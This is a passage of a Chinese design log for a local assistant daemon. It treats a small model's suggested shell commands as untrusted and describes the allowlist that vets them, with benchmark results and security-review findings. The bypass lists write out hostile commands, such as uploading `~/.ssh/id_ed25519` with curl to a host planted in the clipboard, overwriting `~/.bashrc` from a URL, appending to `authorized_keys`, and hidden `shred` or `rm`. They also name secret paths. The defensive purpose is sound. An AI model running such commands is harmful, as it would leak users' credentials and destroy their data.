留一法（每句用其餘 59 句選 floor，平手取較高的）：top1、top2 都選到 0.8（等於關閉），代價 18。

為什麼沒有用（數字的限制）：9 句被擋的有正解句子裡，**只有 r010 一句**兩路第一名相同；
其餘 8 句的 FTS 前十都沒有正解（r011、r029、r014 連語意路第一名也不是，r024、r052 的 bm25 是 0），
「兩路互相佐證」這個前提只成立在 1/9。r010 被救出來後，模型看到正解（在候選裡）卻回 none，所以救援沒有救到任何一句：
所有變體的「正例救出」都是 0（這與上面「限制」的觀察一致：區域截圖的 recipe 沒寫存檔位置）。同時救出的負例裡，r007「網路好慢」、r023「藍牙耳機連不上」、r051「復原剛剛那個」
cosine 0.59–0.68，模型都選了看起來相關的 tldr（Direct 錯誤，各 +3）；這跟全部拿掉規則時的現象一樣，
只是範圍小一些。評估資料只有 60 句、正例只有 22 句，所以「沒有好處」比「有壞處」更確定：
沒有任何設定在不增加 Direct 錯誤的前提下比 18 好。

另一個觀察：被擋的 9 句裡，r033、r038、r042、r052 的正解在 RRF 前 3 名、模型判斷也選對了，
卡在 NoMatch 規則（語意第一名、FTS 沒有；cosine 0.65–0.76）。這四句要靠「語意第一名」的救援，不是「兩路相同」；
但 top1/top2 只看兩路相交，量不到它。下一步若要動 NoMatch 規則，該量的是這個方向，並盯住上面三個負例。

### NoMatch → fallback（2026-10-20 實作，`daemon/src/pod_assistant/fallback.py`）

router 的最後結果是 NoMatch（階段一 NoMatch，或模型判斷 none）時，brain 再呼叫一次 4B Instruct，讓它直接回答。
**沒有工具、不會多步驟**；模型只寫一次 JSON。使用者在 Clarify 選「都不是」（只在判斷模型沒回應時出現）不走 fallback。

**輸出**（JSON schema 約束，`anyOf` 三支）：

```json
{"kind": "chat" | "answer" | "propose",
 "say": [{"tag": "report|proposal|alert|query", "text": "…"}],   // 1–4 段，每段 ≤ 300 字
 "command": "…",                                                  // 只有 propose，≤ 300 字
 "explain": "…"}                                                  // answer、propose 選填，≤ 1200 字
```

**提示**：Pod 的身分與語氣（繁中台灣用語、簡短、不用「您」、細節放 explain）、三種 kind 的用法、這台機器的事實
（Arch、Hyprland 的 Lua 設定、kitty、zsh、pacman／paru、NVIDIA 筆電、nmcli、wpctl、fcitx5）、
模型做不到的事（不能執行、沒有網路與即時資料、看不到先前的指令與輸出、不要說「已執行／已確認」）、
不要編造檔名／路徑／IP／主機／套件名稱、會刪大量資料的要求用 answer。
user 訊息是句子、情境（同判斷，§3 的來源名稱，每個值截 200 字），以及兩路召回 RRF 的前 3 名當「參考」
（title、summary、最多 2 個指令、快捷鍵）。

**模型的輸出是不可信的輸入**：

- 說的話（say、explain）一律經過 s2twp（`enrich.taiwan_text`，保留換行；「許可權」換回「權限」、「臺」換成「台」）；
  **指令本身不轉**：執行的字串要和顯示的完全相同
- 指令要先過 `vet`。**只有白名單上的唯讀用法會變成提案**（2026-10-20 改；之前是黑名單，見下面「為什麼是白名單」）。
  Ready 要同時符合：

  1. 是單純的 argv：沒有任何 shell 語法（`| & ; < > ( ) $` 反引號、`* ? [ ] { }`、`\ ! #`、換行、`VAR=` 開頭），
     `~` 只能是開頭的 `~` 或 `~/`，由 Pod 自己展開成家目錄（提案顯示的就是展開後的路徑）
  2. 程式名稱在 `fallback.READ_ONLY` 裡，而且用法符合它的 `Shape`：允許的子命令、允許的選項（不在表裡的選項一律不行）、
     子命令後面能不能再接參數。包裝程式（env、nice、timeout、xargs、nohup…）都不在表裡
  3. 路徑只收絕對路徑（或 `~/`）：`ls`、`du`、`df`、`lsblk` 的位置參數一定要是絕對路徑，任何參數（含選項的值）不能是 `.`、`..`、`./…`、`../…`
     （指令在不可信的情境目錄裡執行）；解開 `..` 與符號連結後，不能在 `/proc`、`/sys/firmware`、`/dev` 底下
     （`/proc/<pid>/environ` 是別的行程的環境變數；`/dev/stdin`、`/dev/fd/N` 會跟著目前的檔案描述符走）。
     只有 `lsblk` 與 `df` 可以收 `/dev/nvme0n1` 這種裝置檔：它們只印中繼資料，不讀內容，而「看這顆碟」是最常見的問法。
     沒有參數的 `ls`、`du` 看的是執行時的目錄，仍然是 Ready：只會列出名稱與大小，不會印出檔案內容
  4. 整行沒有碰到私密資料：`~/.ssh`、`~/.gnupg`、`~/.password-store`、`~/.local/share/keyrings`、`.env`、`.netrc`、
     `credential`／`token`／`secret`、`id_ed25519` 之類、`/etc/shadow`、`/etc/sudoers`；白名單上的程式也要過這一關

  白名單（第一輪，每一項都是查狀態；寫入的用法不在 Shape 裡）：

  | 程式 | 允許 | 刻意不收 |
  |---|---|---|
  | `df` | `-h -H -T -a -i -l -k -m -t TYPE -x TYPE --output=欄位`、路徑 | `-B`、`--files0-from` |
  | `du` | `-h -s -a -c -x -k -m -d N --max-depth=N --apparent-size --summarize --human-readable`、路徑 | `--files0-from`（會在錯誤訊息裡印出任何檔案的內容）、`--exclude-from`、`-S` |
  | `lsblk` | `-a -b -d -f -l -m -n -p -r -t -J -o 欄位` 與對應的長選項、裝置 | `-O` |
  | `uname` `uptime` `lsusb` `lspci` `ls` | 常用的顯示選項（各自列在表裡），沒有選項的程式不收位置參數 | `ls -I／--hide／--time-style`、`lsusb -D`、`lspci -F` |
  | `ps` | `-e`／`-A`、`-o 欄位`、`-p PID`、`--sort=[+-]欄位`；欄位只有 pid ppid user comm %cpu pcpu %mem pmem rss vsz etime stat nice | BSD 寫法（`ps aux`、`ps e`、`ps eww`：印出每個行程的環境變數）、`-f`、`args`／`cmd`／`command`／`environ` 欄位（別的行程的命令列與環境變數）、沒有位置參數 |
  | `whoami`、`which [-a]`、`hostnamectl [status]` | 只有這些形式 | `hostnamectl hostname X`（設定） |
  | `free` | 單位、`-h`、`-w`、`-t`… | `-s`、`-c`（重複到逾時） |
  | `date` | `-u`、`-I`、`-R`、`--rfc-3339`、`-d`，位置參數只能是 `+格式` | `-s`、`date MMDDhhmm`（設定時間） |
  | `sensors` | `-A`、`-u`、`-j`、`-f`、晶片名稱 | `-s`（設定上下限）、`-c` |
  | `upower` | `-e`、`-d`、`-i 路徑`、`-v`、`-w` | `--monitor`（不會結束） |
  | `ss` | `-tulpnaxw46semiorH` 與對應的長選項、篩選條件 | `-K`（kill）、`-D`（寫檔）、`-F`、`-E`、`-N` |
  | `ip` | `addr`／`link`／`route`／`neigh`（含 `a`、`l`、`r`）＋ 沒有動詞或 `show`／`list`／`ls`；`route get`；`-br -j -4 -6 -s -d -o -c` | `set`、`add`、`del`、`flush`；`-b`／`-batch`、`-force`、`-n`／`netns`。ip 的 `-br` 不拆成 `-b -r` |
  | `nmcli` | 單獨、`general [status]`、`device [status｜show…]`、`device wifi [list…]`、`connection [show…]`、`radio [wifi｜wwan｜all]`（只看）；`-t -p -f -g -c -m -e --active --order`，`--rescan no`（選項不能合併：`-terse` 不是 `-t -e -r…`） | `-s`／`--show-secrets`、`-a`、`--rescan yes`／`auto`（會觸發掃描）、`radio wifi off`、`connection up`、`device wifi connect` |
  | `systemctl` | 單獨、`status`、`is-active`／`is-enabled`／`is-failed`、`list-units`／`list-timers`／`list-unit-files`／`list-sockets`；`--user`、`--failed`、`-a`、`-l`、`--type`、`--state`、`-n`… | `start`／`stop`／`enable`／`disable`／`edit`…；`show`、`cat`（可能印出 Environment= 裡的密碼） |
  | `journalctl` | `-u`、`--user`、`-b [-1]`、`-n`、`-e`、`-x`、`-r`、`-k`、`-p`、`--since`／`--until`、`-o`、`-g`、`-t`、`--no-pager`… | `-f`（不會結束）、`--vacuum-*`、`--rotate`、`--flush` |
  | `pacman` | `-Q` 加任何查詢修飾、`-Ss`／`-Si`／`-Sl`／`-Sg`、`-F`（`-l`、`-x`） | `-S` 單獨（安裝）、`-y`、`-u`、`-R`、`-U`、`-D`、任何長選項 |
  | `hyprctl` | `monitors [all]`、`clients`、`activewindow`、`activeworkspace`、`workspaces`、`devices`、`version`；`-j` | `dispatch`、`keyword`、`reload`、`--batch`、`-i` |
  | `wpctl` | `status`、`inspect`、`get-volume` | `set-volume`、`set-default`… |
  | `rfkill` | 單獨、`list`；`-n -J -r -o` | `block`、`unblock` |
  | `nvidia-smi` | 單獨、`-q`、`-L`、`-x`、`-d TYPE[,TYPE]`、`-i N`、`--query-gpu=…`、`--query-compute-apps=…`、`--format=csv[,noheader][,nounits]`（會叫醒獨顯）。選項不能合併（`-qd` 不行），值要符合格式 | `-pm`、`-pl`、`-r` 之類的設定，`-f`／`--filename`（寫檔），`-l`（不會結束）；`-dci`、`-dm` 這種多個字母的單橫線選項不能照 getopt 拆開，所以不拆 |

  一定要帶值的選項（`-u unit`）會吃掉下一個字；選擇性帶值的（journalctl `-n`、`-b`）不算，下一個字照樣檢查，
  所以 `journalctl -n --vacuum-time=1s` 不會因為「被當成 -n 的值」而放過。

  不是 Ready 的**沒有「執行」選項**；只有 Forceable 可以選「強制執行…」再確認一次（見下面「複製與強制執行」）。
  分類決定顯示時的理由與選項（依序，第一個符合的）：

  | 結果 | 條件 | Pod 的處理 |
  |---|---|---|
  | Unparsable | 不只一行、含控制字元（NUL、C0／C1，含 tab）、含看不見的格式字元（Unicode Cf：雙向文字控制、零寬字元；Zl、Zp）、shlex 解析失敗、空的 | 警告，顯示指令 |
  | Manual（root） | 任何地方出現 sudo／doas／pkexec／su／run0，paru／yay，系統層級的 `systemctl start/stop/…` | 同 recipe 的 sudo：警告並顯示完整指令，請使用者自己執行 |
  | Manual（私密資料） | 上面第 4 點 | 警告「指令會碰到私密資料（.ssh）」並顯示完整指令 |
  | Manual（破壞性） | rm、dd、mkfs、shred、wipefs、fdisk 類、truncate、kill 類、關機類；`chmod/chown -R`；`find -delete`／`-exec`；`git reset --hard`／`clean`／`push -f`；`crontab`（不是 `-l`）；`mv … /dev/null`；`curl|wget` 交給直譯器；fork bomb；`sh -c '…'`、`hyprctl dispatch exec …`、含空白的參數裡面的指令 | 警告（說出理由）並顯示完整指令 |
  | Missing | 某一段的程式不在 PATH | 說明要用到哪個程式、目前沒有，指令僅供參考 |
  | Invented | 佔位符，或句子與情境裡沒有的網址、IP、父目錄也不存在的路徑 | 說明是模型自己填的值 |
  | Interactive | htop、vim、less、watch、ssh、沒有參數的 top／bluetoothctl／python… | 說明要在終端機裡開 |
  | Shown | `會寫入 X`（重新導向）、`用到 shell 語法`、`程式要寫成名字，不能帶路徑`（`/usr/bin/bash`、`./bash`）、`X 會執行另一段程式碼`（直譯器、包裝程式、`sed`、`awk`…，`fallback.CODE_RUNNERS`）、`指令的路徑在 /proc、/sys/firmware、/dev 底下`、`X 不在唯讀清單，也不在可以強制執行的清單上`（READ_ONLY、FORCEABLE 都沒有的程式或用法）、FORCEABLE 的用法但路徑不過關（`會寫到受保護的位置`、`X 已經存在`、`X 只出現在情境裡`、`路徑要寫成絕對路徑`、`X 的內容不是這個程式該處理的格式`）、`沒辦法檢查指令裡的路徑`（檔名太長之類的 OSError）、`檢查指令時出錯` | 「這個指令 Pod 不會代為執行（理由），可以自己複製到終端機確認後再跑。指令：…」▸ 複製 ▸ 解說 ▸ 了解 |
  | Forceable | 用法在 `fallback.FORCEABLE` 白名單上（見下面「強制執行的白名單」），路徑也都過關；理由是這個用法會做什麼（`會開關無線網路`、`會解開封存檔`…） | 「這個指令 Pod 不會直接執行（會做什麼）；可以複製，或選「強制執行…」再確認一次。指令：…」▸ 複製 ▸ 強制執行… ▸ 解說 ▸ 了解 |
  | Ready | 上面四點都符合 | 提案「執行 <指令>」＋ ▸ 執行 ▸ 複製 ▸ 解說 ▸ 取消，**一律要使用者選「執行」**；以 argv 執行，不經 `sh -c` |

  Manual、Missing、Interactive、Invented、Unparsable 的選項是 ▸ 複製 ▸ 解說 ▸ 了解（沒有解說時不列）。

  句子與情境（含剪貼簿、選取）只用來判斷值是不是模型自己填的（Invented），**不會讓指令變成 Ready**：
  能不能執行只看白名單。`vet` 不會丟例外：檢查路徑的 OSError 變成 Shown；brain 呼叫 vet 的地方也包起來，
  vet 出錯時照樣回答（Shown）、照樣寫路由紀錄
- 執行的指令記進 `actions.jsonl`：recipe 記 `model-fallback`、trust 記 `draft`；白名單上的唯讀用法 risk 記 `read`、`forced: false`，
  強制執行的 risk 記 `write`、`forced: true`（不知道它會做什麼，寧可記成會寫入）
- 回覆：chat 直接用模型的段落；answer／propose 先加一段「報告：沒有現成的 recipe，以下是本地模型的回答，未經確認。」，
  重複指令的段落拿掉（指令由提案或警告顯示一次）；有 explain 時提供 ▸ 解說，內容前面標「（以下由本地模型撰寫，未經確認）」
- 失敗（連不上、逾時 30 秒、輸出不合格）：照舊說沒有 recipe，加一句「本地模型目前沒有回應」；log 一行，60 秒內不再呼叫（同判斷）
- `routing.jsonl` 多一個 `fallback` 欄位：model、kind、latency_ms、command、vet（gate 與理由），或 error
- 學習迴圈（design.md §4）之後接在 `brain._execute_model` 成功之後；這一輪不做

#### 選哪個模型（2026-10-20，`experiments/fallback/bench.py`，原始輸出在 `experiments/fallback/out/`）

句子：評估資料裡目前 router（含判斷）最後判 NoMatch 的 47 句（`experiments/fallback/ids.txt`）＋手寫 8 句
（早安、怎麼看 IP、列出最大的五個檔案、把整個家目錄刪掉、用 docker 跑 nginx（沒裝）、把 wifi 關掉、systemd timer 是什麼、殺掉 quickshell）。
Thinking 用 `reasoning_format: "deepseek"`：思考段落分到 `reasoning_content`，JSON grammar 只套在思考之後的回答上（實測可行），max_tokens 4096。

| | Instruct | Thinking |
|---|---|---|
| 第一版提示（55 句） | 52 answer、2 chat、**0 propose**；中位數 2.9 秒、最大 3.9 秒 | 46 句有回答（35 answer、7 propose、4 chat），**8 句想到 4096 token 還沒寫完**；中位數 42 秒、最大 57 秒 |
| 第三版提示（Instruct 55 句；兩者共同 18 句） | 55 句：35 propose（vet：22 可提案、6 Manual、4 Invented、3 Missing）、18 answer、2 chat；中位數 2.9 秒、最大 5.0 秒 | 18 句：8 propose、4 answer、2 chat，**3 句超過 4096 token**；中位數 44 秒 |
| 冷啟動／切換 | 卸載後第一句約 2.3–4.2 秒；從 Thinking 換回來 4.2–5.1 秒（判斷也用 Instruct，所以平常不會切換） | 從 Instruct 換過去 50–61 秒（含思考） |

延遲的限制：Instruct 的時間幾乎都花在生成（約 80 token/s，回答 100–250 token）；Thinking 每句先想 1000–4000 token。
兩個模型在 llama-swap 互斥，用 Thinking 的話，每次 NoMatch 後下一句的判斷還要再換回 Instruct。

品質（逐句人工看過）：

- 兩個都會講錯事實或編造：Instruct「ffmpeg 由 AUR 的 ffmpeg-git 提供」「系統未安裝 ufw」、用 X11 的 `x11grab` 錄 Wayland 螢幕、
  `kscreen-doctor` 設 HDMI；Thinking「連結 dQw4w9WgXcQ 無效」（看不到網路）、「輸入法預設 Shift + Space」、`upower -b`
- Thinking 的段落比較短、比較像 Pod；Instruct 偶爾在 say 裡說「已查詢」（提示禁止仍會出現）
- 都會用情境：r048 的 `terminal.last_output`（pacman 檔案衝突）兩個都解讀對；r011／r012 的選取檔案、r038 的剪貼簿網址都放進指令
- Instruct 第三版 22 個可執行提案中，我判斷 13 個正確（df、nvidia-smi、ip addr、tar／unzip 選取的檔、`nmcli radio wifi off`、yt-dlp…）、
  2 個部分正確、7 個錯（例如 `du … | tail -5` 取到最小的、`hyprctl client list`、互動式的 htop；htop 之後加了 Interactive 擋下）。
  錯的指令都只會失敗，沒有一個是破壞性的：破壞性的與 sudo 的都被 vet 擋成 Manual，佔位符與沒裝的程式也沒有變成提案（這是當時黑名單的結果；之後換成白名單，22 個只剩 4 個能執行，見「為什麼是白名單」）
- 第一版 Instruct 完全不提 propose，是因為提示說「你不能執行任何東西」，它就回答「無法確認」；第三版改說「你自己不能執行，但 propose 的指令會在使用者按執行後由 Pod 執行」
- 第一版的 chat 範例（「今天好累」）被原樣抄去回「早安」「謝謝」「晚安」；改成三個不在測試裡的語氣示範後，「早安 Pod」→「早安。Pod 進入待命。」（語氣示範後來也被原樣抄走，改成不放任何回答，見下面「閒聊交給模型」）

**決定：Instruct**。Thinking 在對話框裡等 30–60 秒不能接受，而且有 15%（8/54）的句子沒有答案，品質也沒有好到抵得過：
兩個都會編造，安全靠 vet，不靠模型。Thinking 留給之後的工具模式（design.md §4），屆時要先解決思考長度（budget 或換模型）。

daemon 實測（`pod-dev serve`，真的 private_data，2026-10-20；秒數是 query 到 say，含召回與判斷）：
「今天好累」2.6 秒（冷啟動）、「台北明天會下雨嗎」1.5、「網路好慢」3.1、「把整個家目錄刪掉」3.0、「每天備份 ~/notes 的 script」3.7、
「剛剛那個指令為什麼錯了」2.2、「怎麼看我的 IP」3.1、「更新系統」2.7、「用 docker 跑 nginx」4.6、「早安 Pod」0.7。

限制：

- 評估是我（Claude）逐句看的，不是使用者確認的標記；句子只有 55 句，其中 Thinking 第三版只跑了 18 句
- 模型不知道這台電腦實際裝了什麼（只看得到提示裡的幾項），所以會提沒裝的工具（Missing 擋下）或錯的旗標（執行會失敗）
- `/org/freedesktop/...` 這類 D-Bus 路徑會被當成不存在的檔案路徑擋下（Invented 的誤判）

#### 為什麼是白名單（2026-10-20，`experiments/fallback/revet.py`）

第一版的 vet 是黑名單：列出危險的程式與寫法，其餘都 Ready（有 shell 語法就用 `sh -c`）。獨立的安全檢視用真的 `vet`
重現了一長串漏洞：反引號與 `if/for/{ … }` 藏指令、`find -exec shred`、`python3 -c`／`perl -e`／`awk system()`、
`nice -n 10 rm`、`>>` 寫進 `~/.ssh/authorized_keys`／`~/.bashrc`／`hyprland.lua`（測試還把 `>>` 釘成 Ready）、
`cp`／`mv`／`sed -i`／`ln -sf` 覆寫、`git config --global`、`systemctl --user disable --now`、`chmod 777 ~/.ssh`、
`curl -F f=@~/.ssh/id_ed25519 <主機>`（主機放在剪貼簿就算「使用者給的」，繞過 Invented）、讀 `~/.ssh`／`.env` 不檢查，
以及路徑元件超過 255 字時 `Path.exists` 丟 ENAMETOOLONG，整輪變成「brain failed」、沒有路由紀錄。
每個洞都要再加一條規則，shell 能藏指令的地方補不完，所以換成白名單：能執行的是一張短表，表外的一律只顯示。
這些漏洞都寫成了 `tests/test_fallback.py` 的測試（`REVIEW_BYPASSES` 等），舊的 vet 放過其中 21／37 句。

用快取的 Instruct 第三版輸出重跑（不呼叫模型；35 個 propose）：Ready 從 21 個（第三版當時 22 個，之後 htop 改成 Interactive）
變成 **4 個**：`nvidia-smi` ×2、`hyprctl monitors`、`ip addr show`。失去 Ready 的 17 個：

| 句子 | 指令 | 判斷 |
|---|---|---|
| r011／r012／r013 | `tar -xzf`／`unzip`／`zip -r` 選取的檔案 | **真的損失**：指令正確，使用者要的就是這個；但它們會寫檔，不屬於唯讀 |
| r039、r042 | `ffmpeg` 縮小影片、`magick` 縮圖 | **真的損失**：正確，但會寫出新檔 |
| r038 | `yt-dlp` 剪貼簿的網址 | **真的損失**：正確，但會連網、寫檔 |
| h6 | `nmcli radio wifi off` | **真的損失**：正確，但改變系統狀態 |
| r033 | `ss -tuln \| grep ':8080'` | **真的損失**：正確；`ss -tuln` 單獨會 Ready，管線不行 |
| r022、r026、r027 | `wpctl status \| grep`、`df -h \| grep`、`du -Sh / \| sort \| head` | 小損失：只部分正確，前半段單獨會 Ready |
| r021 | `hyprctl dispatch hl.dsp.exec_cmd("wpctl set-volume …")` | 不算損失：意圖對，但是透過 dispatch 執行的寫入，正是要擋的寫法 |
| r003、r017、r018、h3、r044 | ffmpeg 錯的參數、`kscreen-doctor`（KDE）、`hyprctl client list`、取到最小的 `du … \| tail`、開 GUI 的 `fcitx5-configtool` | 不算損失：指令本來就錯，或不該由 Pod 開 |

8 個正確的提案變成只顯示：這是換來「model 寫的字永遠不會在使用者按一下之後寫檔、連網或改系統」的代價。
這些寫入的作法該變成 curated recipe（有 slot、有 `risk`，`tar`／`unzip` 正是評估資料裡「解壓縮這個」要的），不是靠模型臨場提。

#### 複製與強制執行（2026-10-20，與使用者討論後決定）

白名單之外的指令以前只能顯示，使用者要自己選取文字、貼到終端機。現在每個模型提的指令都有 ▸ 複製，`FORCEABLE` 白名單上的寫入用法還可以強制執行（第一版是「單純的 argv 都可以」，見下面「強制執行的白名單」）：

- **▸ 複製**：daemon 把**顯示的那段指令原文**交給 `wl-copy`，以 argv 傳（`["wl-copy", "--", 指令]`，不經 shell；`--` 讓 `-` 開頭的指令不被當成選項），
  成功後說「已複製指令。」，這一輪結束。Ready 與 Forceable 複製的是提案顯示的版本（`~/` 已展開，含 Pod 加上的選項）。沒有 `wl-copy` 或失敗時照實說。
  含控制字元（含換行）或看不見的字元（Cf、Zl、Zp，第三次安全檢視後加上組合符號、特殊空白、填充字，見「第三次安全檢視」）的指令不提供複製：ESC 開頭的序列（`\e[201~`）可以提前結束終端機的
  bracketed paste，後面的字就被當成按鍵執行；沒有 bracketed paste 的地方換行會直接執行；雙向文字控制字元讓顯示的和貼上的不一樣
- **▸ 強制執行…**（只有 Forceable）：先顯示「完整指令：<argv>」與「警告：這個指令不在唯讀清單，可能會寫入或改變系統。確定要執行嗎？」
  ▸ 取消 ▸ 確定執行。確定執行才以 argv 執行；顯示的完整指令就是 `Argv.display()`，和執行的完全相同。
  取消排第一個（2026-10-20 第二次安全檢視）：UI 每次出現選項都停在第一個，原本是「確定執行」在前，多按一下 Enter 就執行了
- **shell 語法一律不能強制執行**（決定）：`sh -c` 可以照顯示的原文執行，但 shell 裡藏得住指令。用目前的 vet 量：安全檢視的繞過清單裡
  `if true; then shred -u notes.txt; fi`、`for f in a b; do rm $f; done`、`{ rm notes.txt; }`、`python3 -c '…'`、`perl -e '…'` 都是 Shown（用到 shell 語法）而不是 Manual，
  開放 `sh -c` 等於讓藏起來的 rm 可以強制執行，而寫在明處的 `rm notes.txt` 反而不行。單純的 argv 沒有這個問題：要執行的程式就是第一個字，每個參數都看得到。
  同樣的理由，會執行另一段程式碼的程式（直譯器、`xargs`／`env`／`timeout` 這類包裝、`sed`（`e` 命令）、`awk`）就算是 argv 也不能強制執行：
  `xargs -a list.txt rm` 看起來在跑 xargs，實際上在刪檔
- **永遠不能執行**（強制也不行）：root、破壞性、私密資料（Manual）、模型自己填的值（Invented）、無法解析（Unparsable）、沒裝的程式（Missing，跑了只會失敗）、
  互動式程式（Interactive，沒有終端機）。這些照樣可以複製：要不要在終端機自己跑，由使用者決定
- **狀態**：等選項的狀態各自是一個型別，不是旗標：`ModelProposal`（Ready）、`ModelForceable`、`ModelShown`、`ForceConfirm`（第二次確認），
  共用 `ModelCommand`（原句、情境、顯示的原文、解說）。每個狀態只接受它列出的選項，其餘的 `choose`（過期或不在清單上）只回 `state: idle`
- 協定不用改：都是 `say` 加 `options`（`copy`、`force`、`confirm`、`ok`，見 `schema/protocol.md`）
- 剪貼簿的內容由背景的 `wl-copy` 提供：pod-daemon 重啟時 systemd 會把它跟著停掉，剪貼簿就空了
- 執行端也因此改了：`executor.ProcessExecutor` 以前等子行程的 stdout／stderr 管線關閉（`communicate()`）。`wl-copy` 設好剪貼簿後 fork 到背景、
  沒有關 stderr，管線就一直開著：daemon 會卡到 60 秒逾時，逾時的 `killpg` 再把背景的 `wl-copy` 殺掉、剪貼簿跟著清空
  （wl-clipboard 2.3.0 的原始碼：背景化時只把 stdin、stdout 接到 /dev/null）。現在等的是行程結束，結束後再等 0.2 秒收完輸出就關掉管線；
  `tests/test_executor.py` 用「背景跑 sleep 30」重現，舊的寫法在 5 秒逾時
- 輸出有上限（第二次安全檢視：`yes` 可以強制執行，輸出寫到 tmpfs 的暫存檔再整個讀進記憶體）：每個串流只留最後 64 KB，
  超過 16 MB 就殺掉整個行程群組，結果標 `flooded`，Pod 說「指令的輸出超過 16 MB，已經中止。」。不用 `RLIMIT_FSIZE`：它也會限制 ffmpeg 寫出的影片

#### 強制執行的白名單（2026-10-20，第二次安全檢視之後）

第一版的 Forceable 是「READ_ONLY 以外、單純的 argv 都能強制執行」，只擋直譯器類（CODE_RUNNERS）與 /proc 之類的路徑。
第二次獨立安全檢視用真的 `vet` 列出 65 個能強制執行的繞過（`daemon/tests/test_forceable.py` 的 `REVIEW_FORCE_BYPASSES`、`REVIEW_URL_BYPASSES`）：

- 程式帶路徑：`/usr/bin/bash /tmp/x.sh`、`/usr/bin/env bash …`、`./bash …`（CODE_RUNNERS 比對的是原字，`_label` 用的是 basename）
- 會執行別的程式、留下常駐設定或破壞資料的程式：`systemd-run`、`hyprctl dispatch exec`／`keyword exec-once`、`kitty -e`、`qs -p`、`xdg-open`、
  `gdb -ex shell`、`make`、`cargo run`、`npx`、`uv run`、`tar --to-command`、`git -c core.pager=…`、`git config --global core.hooksPath`、
  `systemctl --user enable`／`link`、`dbus-send`、`hyprctl dispatch exit`、`dconf reset`、`git branch -D`、`journalctl --vacuum-*`、`yes`……
- 剪貼簿放了攻擊者的網址，Invented 就不擋：`curl -o ~/.bashrc 網址`、`curl -T ~/.bashrc 網址`、`git clone 網址`

這和第一版的黑名單 vet 是同一個前提的失敗（「不在清單上的就沒事」），所以**換成白名單**：能強制執行的是一張短表，每一項寫出為什麼安全。
修好之後 65 個全部是 Shown（以前 65 個都是 Forceable）。

| 程式 | 允許的用法 | 不收 |
|---|---|---|
| `nmcli` | `radio wifi\|all on\|off` | 其他寫入（`connection delete`…） |
| `rfkill` | `block\|unblock wifi\|bluetooth` | `all` 與其他種類 |
| `tar` | 只有解開：`-x` 加 `-f 封存檔 -C 目錄`（`-C` 必填，只能是封存檔所在的目錄或它底下以封存檔命名的子目錄，`a.tar.gz` → `a`）；`-z -j -J -v -k`。**Pod 一定加 `-k`**（不覆寫已有的檔案） | `-c`（打包，第三次安全檢視）、任何長選項（`--to-command`、`--checkpoint-action`、`--use-compress-program`）、`-I`、`-T`、`-P`、舊式的 `tar xzf` |
| `unzip` | `檔案 -d 目錄`（必填，規則同 tar `-C`）、`-q`、`-n`。**Pod 一定加 `-n`** | `-o`（不問就覆寫）、其他選項 |
| `magick` | `輸入 [選項] 輸出`，兩個都是點陣圖副檔名；`-resize`／`-thumbnail`（`W`、`WxH`、`xH`、`Wx`，每邊 ≤ 8192，或 `N%`，N ≤ 400）、`-quality`、`-strip`、`-flatten`、`-auto-orient`、`-background 顏色名`、`-rotate`。**Pod 一定加 `-limit memory 1GiB -limit disk 2GiB`** | `-script`、`-write`、`-draw`、`-fx`、`msl:` 之類的編碼器前綴、`@檔案`、`@`（面積）與 `WxH%` 這類幾何、更大的尺寸 |
| `ffmpeg` | `-i 輸入 [選項] 輸出`，一個輸入、一個輸出，輸出是常見影音副檔名；`-vf scale=W:H`（每邊 ≤ 8192 或 -1／-2）、`-c:v`／`-c:a`、`-b:v`／`-b:a`、`-crf`、`-r`（≤ 120）、`-t`、`-ss`、`-preset`、`-an`、`-vn` | `-f`（muxer 由副檔名決定，選不到 hls、segment）、`-y`、`-map`、`-filter_complex`、其他濾鏡（`movie=` 會讀別的檔）、協定（`http:`、`pipe:`、`concat:`） |
| `mkdir` | `[-p] [-v] 目錄…` | `-m` |

Pod 加上的選項（`Writes.adds`）就在要執行的 argv 裡：提案的「指令：…」、確認的「完整指令：…」、▸ 複製 拿到的都是它，和執行的完全相同。

用法符合之後，路徑還要過關（`fallback._force_refusal`，依序）：

1. **絕對路徑**（開頭的 `~/` 先展開）：相對路徑指到哪裡由 Pod 的工作目錄決定，那是情境給的；原始的路徑參數裡**不能有 `..` 這一段**（正規化之前就檢查，第四次檢視）
2. **每個路徑都要是使用者在句子裡說的**（第三次安全檢視後改）：從句子取出絕對路徑與 `~` 開頭的路徑，展開 `~`、把 `//` 併成 `/`、解開 `/./` 與 `..`，
   和指令裡同樣正規化的路徑**整條比對**，不比子字串；說過的路徑的上層目錄不算說過；情境（剪貼簿、選取、終端機輸出、cwd）裡的路徑一律不算。
   不必另外說的只有跟著說過的輸入走的路徑（`Writes.beside`）：解壓縮的目的地是封存檔所在的目錄或以它命名的子目錄；轉檔的輸出在輸入旁邊、
   檔名以輸入的主檔名開頭（`a.png` → `a.jpg`、`a-small.webp`）。代價：「解壓縮這個」配上選取的檔案（r011）只能複製，要說出路徑才能強制執行；
   「解壓縮 a.tar.gz」（只有檔名、cwd 在情境裡）也不行
3. **寫入的位置**（輸出檔、`-C`、`-d`、mkdir 的目錄）在可寫入的地方：家目錄底下、`/tmp`、`/run/media`、`/media`、`/mnt`，而且路徑裡**任何一段**都不是 `.` 開頭
   （`~/Downloads/.git/hooks`、`/tmp/x/.config` 也不行）；字面上與解開符號連結之後都要符合，也不能在 PATH 上的目錄裡。這是白名單：`~/.bashrc`、`~/.config/**`（autostart、systemd、hypr）、
   `~/.local/**`（bin、applications、systemd）、`/etc`、`/usr`、`/boot` 都不在裡面；家目錄本身也不行（解壓縮會寫出 `.bashrc`）
4. **不覆寫**：輸出檔已經存在就不行；解壓縮由 Pod 加上的 `tar -k`、`unzip -n` 保留已有的檔案
5. **目的地裡沒有符號連結**：已經存在的 `-C`／`-d`／mkdir 目錄本身是符號連結，或底下（最多掃 20000 個項目，掃不完也算）有符號連結就不行。
   `-k`／`-n` 只擋覆寫：第一個封存檔種下 `lnk -> 別處/`，第二個寫 `lnk/f`，`f` 就寫到別處（GNU tar 加 `-k` 實測照樣寫出）。
   沒有改成「目的地一定要是新的空目錄」：`tar -C` 的目錄要已經存在，一行指令做不到，解在封存檔旁邊這個最常見的用法就不能強制執行了
6. **輸入的內容**：magick 的輸入開頭要是 PNG、JPEG、GIF、WebP、BMP、TIFF、AVIF／HEIC，而且要確定只有一張圖（見下面「第四次安全檢視」：只有 JPEG、BMP、沒有 `acTL` 的 PNG）；ffmpeg 的要是 Matroska、MP4／MOV、Ogg、FLAC、MP3、WAV、AVI。
   兩者都依內容選解碼器，改了副檔名的 MVG（ImageTragick）或 HLS 播放清單會讀別的檔或連網。只讀一般檔案（先看 `stat`），以 `O_NONBLOCK` 開：
